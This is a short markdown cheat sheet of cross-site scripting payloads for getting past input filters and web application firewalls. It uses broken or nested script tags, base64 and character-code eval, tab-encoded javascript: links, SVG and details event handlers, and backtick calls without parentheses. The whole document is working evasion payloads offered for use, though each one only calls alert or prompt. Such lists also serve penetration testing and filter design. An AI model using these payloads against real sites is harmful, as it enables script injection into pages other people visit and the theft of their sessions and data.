# Bypass Techniques

### Tag Filters

```
<script x>alert(1)</script>
<scrscriptipt>alert(1)</scrscriptipt>
<scr<script>ipt>alert(1)</script>
```

### String Filters

```
eval(atob('YWxlcnQoMSk='))
eval(String.fromCharCode(97,108,101,114,116,40,49,41))
top['al'+'ert'](1)
```

### WAF Bypass

```
<a href="j&Tab;a&Tab;v&Tab;asc&Tab;r&Tab;ipt:alert&lpar;1&rpar;">Click me</a>
<svg><animate onbegin=alert(1) attributeName=x></animate>
<details ontoggle=alert(1)>
```

### Alert Function Alternatives

```javascript
confirm();
prompt();
console.log();
eval();
```

### Event Handler Alternatives

```html
onload onfocus onmouseover onblur onclick onscroll
```

### Parentheses Filtering Bypass

```javascript
<script>alert`1`</script>
<img src=x onerror=alert`1`>
<img src=x onerror=prompt`1`>
javascript:prompt`1`
javascript:alert`1`
```
